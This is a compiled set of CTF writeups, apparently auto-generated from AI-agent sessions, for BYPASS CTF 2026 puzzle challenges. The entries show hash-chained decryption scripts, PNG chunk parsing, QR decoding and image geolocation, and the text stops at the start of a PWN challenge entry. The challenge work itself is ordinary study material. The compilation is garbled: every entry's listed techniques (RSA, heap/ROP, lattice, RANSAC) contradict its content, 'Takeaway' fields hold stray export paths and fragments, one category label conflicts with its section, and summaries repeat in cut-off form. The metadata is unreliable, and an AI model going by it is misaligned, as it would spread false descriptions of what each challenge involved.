> Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving route register

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Miscellaneous/silver lake supply run/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/silver%20lake%20supply%20run)
- **Key Artifacts:** `Silver_Lake_Supply_Run.txt`, `archive-output.txt`, `outer-output.txt`, `solve.py`, `solver-output.txt`

## Challenge Overview & Key Insight
Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving route register documents hazardous crossings, limited supplies, delayed departures and a series of difficult logistical decisions. The travelers updated their plans as conditions changed, leaving behind a record of their reasoning.

**Recon & Observations:** Analyzed provided Miscellaneous artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately so its canonical answer derives the stream-cipher key that decrypts the next stage: 1. Stage 1 (`W01`–`W43` → `W44`): 43 chained JSON algorithmic records decrypting via a `BLAKE2s` counter-mode stream cipher keyed by `SHA-256(compact_canonical_json(previous_result))`, culminating in an ASCII archive token (`W44`). 2.

1. BYPASS CTF 2026 — Recovered Technical Writeup (Silver Lake Supply Run): > Scope note: This document covers the single challenge solved in conversation `b3a459b9-827e-4dd5-b86b-a37b7a28683c` (Silver...
2. Challenge Description: Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving rout
3. Solution: #### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately so
4. C. Missing Information: - Official challenge category: Not included in the original challenge prompt text. (Categorized descriptively as Misc / Algorithmic / Cryptography based on challenge cont
5. D. Export: This writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`

## Key Commands / Script
```python
import base64
import hashlib
import hmac
import sys
import zlib

TOKEN = b"b89fee0bfd51fe1eb0df73eb2ec37871a3fdee450f746a3f677619a3ba21885a"
NONCE = bytes.fromhex("1c0bb37de49280c0df156f9f029c3742")
EXPECTED_SHA256 = "5c6344480ba85359536eec9c0f88eee089daf58d3b20b3dee116b6825d733d56"

def decrypt_archive(b64_data: str) -> bytes:
    ct = base64.b64decode("".join(b64_data.split()))
    key = hashlib.sha256(TOKEN).digest()
    stream = bytearray()
    ctr = 0
    while len(stream) < len(ct):
        stream.extend(hmac.new(key, NONCE + ctr.to_bytes(4, "big"), hashlib.sha256).digest())
        ctr += 1
    xored = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))
    pt = zlib.decompress(xored)
    actual = hashlib.sha256(pt).hexdigest()
    print(f"len={len(pt)}, sha256={actual}, match={actual == EXPECTED_SHA256}")
    return pt

if __name__ == "__main__":
    b64_path = sys.argv[1] if len(sys.argv) > 1 else "sealed.b64"
    pt = decrypt_archive(open(b64_path).read())
    out = "Silver Lake Supply Run.txt"
    open(out, "wb").write(pt)
    print(f"Wrote {out}")
```

## Verified Flag
```text
BYPASS_CTF{0n3_m0r3_m1l3_83f0r3_d4wn}
```

## Takeaway
This writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`

---

### The Reservoir Crossing

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, RANSAC, ELF / Binary RE, Heap / ROP Pwn

## Challenge Description
> A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and conflictin

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Miscellaneous/reservoir crossing/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/reservoir%20crossing)
- **Key Artifacts:** `The_Reservoir_Crossing.txt`, `register-output.txt`, `repair-output.txt`, `solve_register.py`, `solver-output.txt`

## Challenge Overview & Key Insight
A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and conflicting schedules. Determine which plans could actually have worked, and the register may reveal why the group never reached its destination. > > Flag format: `BYPASS_CTF{...}` Provided Resources:

**Recon & Observations:** Analyzed provided Miscellaneous artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, and Relief assignment). Hash the compact ASCII JSON array of their results with SHA-256 (lowercase hex) to obtain the native token. 2. Stage 1 (`notebook`): Use the native token to decrypt a chained sequence of 21 sealed field notes.

1. 1. The Reservoir Crossing: Points: 100 Author: `jasuskixd`
2. Challenge Description: > A small group of survivors attempted to cross a flooded reservoir with a limited supply of food and fuel. Their route register contains several plans, measurements and
3. Solution: #### Challenge Overview The challenge consists of two stages: 1. Stage 0 (`register`): Solve three exact combinatorial optimization problems (Fuel route, Dispatch jobs, a
4. C. Missing Information: - Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFI

## Key Commands / Script
```python
import json, hashlib, hmac, struct, base64, zlib
from pathlib import Path

SCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/a8356515-5d0a-4f3c-9a5b-4044de67fb79/scratch')

with open(SCRATCH / 'data.json') as f:
    DATA = json.load(f)

SALT = bytes.fromhex(DATA['notebook']['salt'])

def decrypt_page(n, prev_answer):
    page = DATA['notebook']['pages'][n - 1]
    assert page['number'] == n
    body = bytearray(base64.b64decode(page['body']))
    if n == 1:
        body[854] ^= (0x65 ^ 0x62)
    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()
    stream = bytearray()
    c = 0
    while len(stream) < len(body):
        stream.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())
        c += 1
    full = bytes(a ^ b for a, b in zip(body, stream))
    plain = zlib.decompress(full)
    sha = hashlib.sha256(plain).hexdigest()
    assert sha == page['sha256'], f"Page {n} SHA mismatch: {sha} != {page['sha256']}"
    text = plain.decode('utf-8')
    (SCRATCH / f'page_{n:02d}.txt').write_text(text)
    return text
```

## Verified Flag
```text
BYPASS_CTF{c4rry_7h3_w319h7_70937h3r}
```

## Takeaway
- Official challenge category: Not stated in the prompt. Classified as Misc / Algorithmic based on challenge content. - Reference writeup PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached in this session.

---

### Winter Protocol

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Provided Reso

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Miscellaneous/winter protocol/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/winter%20protocol)
- **Key Artifacts:** `Winter_Protocol.txt`, `dispatch-output.txt`, `solve_dispatch.py`, `solver-output.txt`

## Challenge Overview & Key Insight
An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,256,837` bytes - SHA-256: `0239c0c34bced59cb0ee0a63df3d7d9c79d7e9ff6129b752647898247b8a59cd` - Extracted single file: `Winter_Protocol.txt` - Size: `1,552,463` bytes (`56` lines) - SHA-256:...

**Recon & Observations:** Analyzed provided Miscellaneous artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer budget-constrained graph optimization problem (`budget = 228`). Solving that initial problem produces a `DISPATCH-...` string that unlocks Record 1.

1. 1. Winter Protocol: Points: 200 Author: `jasuskixd`
2. Challenge Description: > An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived. > > Flag format: `BYPASS_CTF{...}` Pro
3. Solution: #### Challenge Overview `Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer
4. C. Missing Information: - Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`). - Other c

## Key Commands / Script
```python
{
  "edition": "second set",
  "count": 55,
  "stream": "XOR SHAKE256(domain ASCII || sequence u32be || previous UTF-8); inflate zlib",
  "sequence": "1-based",
  "initial": "recovered dispatch",
  "previous": "canonical record answers in printed order, joined by LF, no trailing LF",
  "terminal": "UTF-8 flag",
  "record_encoding": "UTF-8 JSON with cases array",
  "domain": "WP",
  "transport": "First line JSON. Each remaining line: decimal archive sequence|base85 ciphertext. Dispatch: start at node zero before layer zero, choose one edge per chronological layer; edge=[prior,dest,cost,reward]. Maximize total reward with total cost <= budget, tie by lexicographically smallest complete node sequence. Read destination glyph of each layer."
}
```

## Verified Flag
```text
BYPASS_CTF{winter_protocol_ab5a310c75cfd31b3c68c296e79018fb}
```

## Takeaway
- Official CTF category for Winter Protocol (the prompt included only the title, point value `200`, author `jasuskixd`, description, and `Winter_Protocol.zip`).

---

### WLF Roll Call

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, Reed-Solomon / ECC, Heap / ROP Pwn, SAT / Z3 Solver

## Challenge Description
> WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own obser

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Miscellaneous/wlf roll call/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/wlf%20roll%20call)
- **Key Artifacts:** `WLF_Roll_Call.csv`, `inspect_artifact.py`, `outer-output.txt`, `solver-output.txt`, `sudoku-output.txt`

## Challenge Overview & Key Insight
WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own observations about residents, assignments and living arrangements, but much of the original register is missing. The surviving entries sometimes appear inconsistent when considered alone.

**Recon & Observations:** Analyzed provided Miscellaneous artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfaction puzzles (`C01`–`C35`). Each solved record's canonical JSON output is hashed with SHA-256 to derive the BLAKE2b stream cipher key that decrypts the next sealed page. Page 36 decrypts to an ASCII token that unlocks an embedded base64 + HMAC-SHA256 + zlib archive containing `WLF Roll Call.csv` (315,421 bytes). 2.

1. Challenge Description: > WLF Roll Call > 150 > Author: jasuskixd > > The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their
2. Solution: #### Challenge Overview WLF Roll Call is a two-stage chained puzzle-and-decryption archive: 1. Stage 1 (`WLF_Roll_Call.csv`): 35 sequential logic and constraint-satisfact
3. C. Missing Information: The following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3. Screenshots — No sc

## Key Commands / Script
```python
import hashlib, json, struct

def canonical_json(obj):
    return json.dumps(obj, separators=(',', ':'), ensure_ascii=True).encode('utf-8')

def decrypt_page(prev_result, sealed_rec):
    key = hashlib.sha256(canonical_json(prev_result)).digest()
    nonce = bytes.fromhex(sealed_rec['nonce'])
    ct = bytes.fromhex(sealed_rec['ciphertext'])
    stream = bytearray()
    counter = 0
    while len(stream) < len(ct):
        h = hashlib.blake2b(nonce + struct.pack('>I', counter), key=key, digest_size=32).digest()
        stream.extend(h)
        counter += 1
    pt = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))
    assert hashlib.sha256(pt).hexdigest() == sealed_rec['digest']
    return json.loads(pt.decode('utf-8'))
```

## Verified Flag
```text
BYPASS_CTF{3v3ry_m1551n9_f4c3_m4773r3d}
```

## Takeaway
The following items are not present in the available conversation history and should be recovered manually if needed for the final team submission: 3.

---

## OSINT

### Aster Meridian

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC, RANSAC

## Challenge Description
> - Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final jou

## Artifact / Resource Link
- **Repository Folder:** [artifacts/OSINT/Aster Meridian/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Aster%20Meridian)
- **Key Artifacts:** `Aster_Meridian.png`, `inspect_artifact.py`, `inspection-output.txt`, `matching-output.txt`, `solve_atlas.py`

## Challenge Overview & Key Insight
- Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her final journey. - Flag format: `BYPASS_CTF{...}` Provided Resources: - `media_1798307204465_5d6894be.png` — 1910×1280 RGB PNG image (754,871 bytes) showing the ASTER MERIDIAN — REGIONAL SURVEY – ATLAS map, six 11×11 plates (`PLATE A`–`PLATE F`), a...

**Recon & Observations:** Analyzed provided OSINT artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dispatch string (`DISPATCH-...`) recovered by aligning six rotated/reflected sub-plates onto a 96×96 character grid using a faulty pairwise squared-distance matrix.

1. Challenge Description: - Points: 250 - Author: `jasuskixd` - Original Description: > A Firefly surveyor vanished outside the quarantine zone. A weathered map is the only surviving record of her
2. Solution: #### Challenge Overview Aster Meridian is a multi-stage forensic and algorithmic challenge embedded inside a single PNG file. The visible map encodes a Base32 initial dis
3. C. Missing Information: 1. Official challenge category label for Aster Meridian (the prompt supplied the title `Aster Meridian`, score `250`, author `jasuskixd`, description, and flag format, wi
4. D. Export: This document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`

## Key Commands / Script
```python
import struct, hashlib, zlib, json, re, html as htmllib
from pathlib import Path

PNG_PATH = "/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/.user_uploaded/media_1798307204465_5d6894be.png"
STATE_PATH = Path("/home/gulshan/.gemini/antigravity/brain/2110cc48-2737-43e3-b9f3-8c2f248978db/scratch/state.json")

INIT_DISPATCH = "DISPATCH-01629CC0CE001A579D554B8DF018F5B5DD0F5FD99705ACAD"

def load_astr():
    data = open(PNG_PATH, "rb").read()
    astr = {}
    i = 8
    while i < len(data):
        length = struct.unpack(">I", data[i:i+4])[0]
        ctype = data[i+4:i+8]
        payload = data[i+8:i+8+length]
        if ctype == b"aSTr":
            seq = struct.unpack(">I", payload[:4])[0]
            astr[seq] = payload[4:]
        i += 12 + length
        if ctype == b"IEND":
            break
    return astr

ASTR = load_astr()

def decrypt(seq, prev_str):
    ct = ASTR[seq]
    h = hashlib.shake_256(b"AM" + struct.pack(">I", seq) + prev_str.encode("utf-8")).digest(len(ct))
    return zlib.decompress(bytes(a ^ b for a, b in zip(ct, h))).decode("utf-8")

def parse_articles(html_text):
    arts = []
    for m in re.finditer(r'<article><h2>(.*?)</h2><pre>(.*?)</pre><script type="application/json">(.*?)</script></article>', html_text, re.S):
        arts.append((htmllib.unescape(m.group(1)), htmllib.unescape(m.group(2)), json.loads(m.group(3))))
    return arts
```

## Verified Flag
```text
BYPASS_CTF{aster_meridian_4736c9080580fed527069271c3a36b3f}
```

## Takeaway
This document has been exported to: - `BYPASS_CTF_2026_Recovered_Writeups.md`

---

### Greedy Admins

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** ELF / Binary RE, Heap / ROP Pwn, Geolocation / OSINT

## Challenge Description
> Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accurate hint >

## Artifact / Resource Link
- **Repository Folder:** [artifacts/OSINT/Greedy Admins/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Greedy%20Admins)
- **Key Artifacts:** `flag_candidate.txt`, `send_money_get_flag.jpeg`, `solve.py`, `solver-output.txt`

## Challenge Overview & Key Insight
Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accurate hint > - 20 — the flag > > Maybe they are greedy. Maybe the till has been empty all along, and all they ever wanted was for you to look up from it. > > What leaves your hand does not come back.

**Recon & Observations:** Points: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The QR code contains a UPI payment URI. The name-removal clue indicates that the family name should be removed from the username while preserving the rest of the handle exactly. The challenge explicitly warns that money is non-refundable. The investigation did not require or involve making a payment.

1. Greedy Admins?: Points: 150 Author: Jack Sparrow Category: Miscellaneous Recovery status: Requires Manual Verification
2. Challenge Description: > Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accur
3. Solution: #### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The Q
4. Missing Information: The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloade

## Key Commands / Script
```python
Decoded payload:
upi://pay?pa=singh.make.me.richh@fam

Remove the family-name prefix:
singh.make.me.richh@fam
^^^^^^
       └─ remove prefix and separator

Remaining handle:
make.me.richh@fam
```

## Verified Flag
```text
BYPASS_CTF{make.me.richh@fam}
```

## Takeaway
The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloaded image, if different from the supplied image. 3.

---

### Jackson's Lost Patrol (OSINT)

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** LSB / Stego, SAT / Z3 Solver

## Challenge Description
> Approach-First Cartographic & Cryptographic Forensics: Modular Affine Panel Calibration, D4 Plate-to-Atlas Alignment & 16-Bulletin Chained aSTr Decryption

## Artifact / Resource Link
- **Repository Folder:** [artifacts/OSINT/jacksons-lost-patrol/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/jacksons-lost-patrol)
- **Key Artifacts:** `Jacksons_Lost_Patrol.png`, `align_plates.py`, `align_plates_exact.py`, `ans_01.txt`, `ans_02.txt`

## Challenge Overview & Key Insight
Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate: Stage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors,...

**Recon & Observations:** 3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption Parsing PNG chunks in Jacksons_Lost_Patrol.png reveals a Survey tEXt JSON chunk and a binary caPT archive. The Survey header defines modulus M = 31, a terrain palette, 5 anchor_colors, and 6 panels (each 31×31).

## Step-by-Step Approach / Exploit / Math
Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate: Stage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).

1. Approach-First Methodology & Architecture: Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png).
2. Step-by-Step Technical Walkthrough: 3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption
3. Visual Evidence & 3-Stage Pipeline Diagram: Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain.

## Verified Flag
```text
BYPASS_CTF{7h3_5n0w_k3p7_0ur_53cr37}
```

## Takeaway
Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

### Overlook Milepost

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, LSB / Stego

## Challenge Description
> A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings confl

## Artifact / Resource Link
- **Repository Folder:** [artifacts/OSINT/Overlook Milepost/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Overlook%20Milepost)
- **Key Artifacts:** `Overlook_Milepost.png`, `inspect_artifact.py`, `inspection-output.txt`, `map-output.txt`, `solve_map.py`

## Challenge Overview & Key Insight
A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings conflict with one another. The map may still reveal where the missing scouts stopped and what they recovered at those locations.

**Recon & Observations:** Analyzed provided OSINT artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solving the four charts yields a SHA-256 native token that unlocks the first page of a 20-page encrypted chain (`notebook`). Each decrypted JSON note presents a self-contained combinatorial, geometric, or data-recovery problem whose exact canonical answer string derives the key for the next page.

1. 1. Overlook Milepost: Points: 100 Author: `jasuskixd`
2. Challenge Description: > A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some read
3. Solution: #### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solv
4. C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2. Official Challenge

## Key Commands / Script
```python
import json, hashlib, hmac, struct, base64, zlib
from pathlib import Path

SCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/30eaf175-bd2a-4080-ad7b-2d44d7341682/scratch')
SURVEY = json.load(open(SCRATCH / 'survey.json'))
SALT = bytes.fromhex(SURVEY['notebook']['salt'])
PAGES = SURVEY['notebook']['pages']

def decrypt_page(n, prev_answer):
    page = PAGES[n-1]
    assert page['number'] == n
    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()
    body = base64.b64decode(page['body'])
    stream = bytearray()
    counter = 0
    while len(stream) < len(body):
        stream.extend(hmac.new(key, struct.pack('>HI', n, counter), hashlib.sha256).digest())
        counter += 1
    raw = bytes(b ^ s for b, s in zip(body, stream))
    plain = zlib.decompress(raw)
    assert hashlib.sha256(plain).hexdigest() == page['sha256'], f"sha256 mismatch on page {n}"
    txt = plain.decode('utf-8')
    (SCRATCH / f'page{n}.txt').write_text(txt)
    return txt
```

## Verified Flag
```text
BYPASS_CTF{7h3_r04d_83nd5_70w4rd_h0m3}
```

## Takeaway
1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2.

---

### Sable Waypoint

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took

## Artifact / Resource Link
- **Repository Folder:** [artifacts/OSINT/Sable Waypoint/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/OSINT/Sable%20Waypoint)
- **Key Artifacts:** `Sable_Waypoint.png`, `dispatch-output.txt`, `inspection-output.txt`, `matching-output.txt`, `solve_atlas.py`

## Challenge Overview & Key Insight
Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Sable_Waypoint.png` (`1,335,404` bytes, `1910×1280` RGB PNG; SHA-256: `d17d88c6272a1f9e4b23a4f56000b9afc782bc604d3ee38a95d9933f14b427d4`) - Originally uploaded to chat as a...

**Recon & Observations:** Analyzed provided OSINT artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×11` colored sub-plates (`A`–`F`) contain numbered waypoints (`01`–`16`). Matching each plate against a `96×96` colored character Atlas yields 3 candidate placements per plate (1 true location + 2 decoys).

1. Challenge Description: > Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the rout
2. Solution: #### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×
3. C. Missing Information: 2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c "..."` invocations rather than saved as separate `.py` files on disk (thou

## Key Commands / Script
```python
import hashlib
import json
import os
import re
import struct
import zlib

PNG_PATH = os.path.join(os.path.dirname(__file__), "Sable_Waypoint.png")
CACHE_DIR = os.path.join(os.path.dirname(__file__), "records")
DISPATCH = "DISPATCH-5F3100691AD21B69D9C9035F8BB05A2953848C23088A9C43"
DOMAIN = b"SW"


def load_astr():
    raw = open(PNG_PATH, "rb").read()
    pos = 8
    chunks = {}
    while pos < len(raw):
        ln = struct.unpack(">I", raw[pos : pos + 4])[0]
        ctype = raw[pos + 4 : pos + 8]
        data = raw[pos + 8 : pos + 8 + ln]
        pos += 12 + ln
        if ctype == b"aSTr":
            seq = struct.unpack(">I", data[:4])[0]
            chunks[seq] = data[4:]
        elif ctype == b"IEND":
            break
    return chunks


def decrypt_record(seq, previous, chunks=None):
    if chunks is None:
        chunks = load_astr()
    ct = chunks[seq]
    key = hashlib.shake_256(DOMAIN + struct.pack(">I", seq) + previous.encode("utf-8")).digest(len(ct))
    pt = bytes(a ^ b for a, b in zip(ct, key))
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{sable_waypoint_8b7d50e9025cd3bed12be7d41c92d9e6}
```

## Takeaway
2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c "..."` invocations rather than saved as separate `.py` files on disk (though `chain.py`, all 55 `rec_XXX.html` files, and all 54 `ans_XXX.txt` files are...

---

### The Forgotten Supply Cache

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Heap / ROP Pwn, Geolocation / OSINT

## Challenge Description
> OSINT Geolocation: Clean-JPEG Triage, Car-Roof Reflection Inversion & NYC Park Place Multi-Source Triangulation

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM metadata and zero trailing bytes. Because metadata-based pivoting yields nothing, geolocation relies entirely on visual micro-clues: specifically, a vertically inverted reflection on a parked car roof revealing storefront signage ('Salad Box', door number '44'), an...

**Recon & Observations:** Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and no post-EOI (0xFFD9) appended payload.

## Step-by-Step Approach / Exploit / Math
4.1 Car-Roof Reflection Inversion Inspecting specular reflections across the roof of a parked vehicle in the foreground reveals mirrored storefront lettering and building numbers. Applying a vertical flip (ImageOps.flip) restores upright readability, exposing 'Salad Box' at street number 44. 4.2 Multi-Source NYC Triangulation (OSM, NYC GeoSearch, KartaView 360°)

1. Executive Summary & Threat/Puzzle Model: The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM...
2. Artifact Triage & Container/Filesystem Forensics: Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and...
3. Step-by-Step Technical Walkthrough: 4.1 Car-Roof Reflection Inversion
4. Visual Evidence & Screenshot Integration: Figure 5.1 — Original Challenge Image (1920×543 JPEG, zero APP/EXIF/XMP/COM segments, zero trailing bytes).
5. Remediation & Defensive Takeaways: Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable...

## Verified Flag
```text
BYPASS_CTF{7_eleven}
```

## Takeaway
Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable reflections of opposite-side signage.

---

## PWN

### Cuttlefish

- **Team:** NotSoSad
- **Category:** PWN
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, Heap / ROP Pwn

## Challenge Description
> A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 1

## Artifact / Resource Link
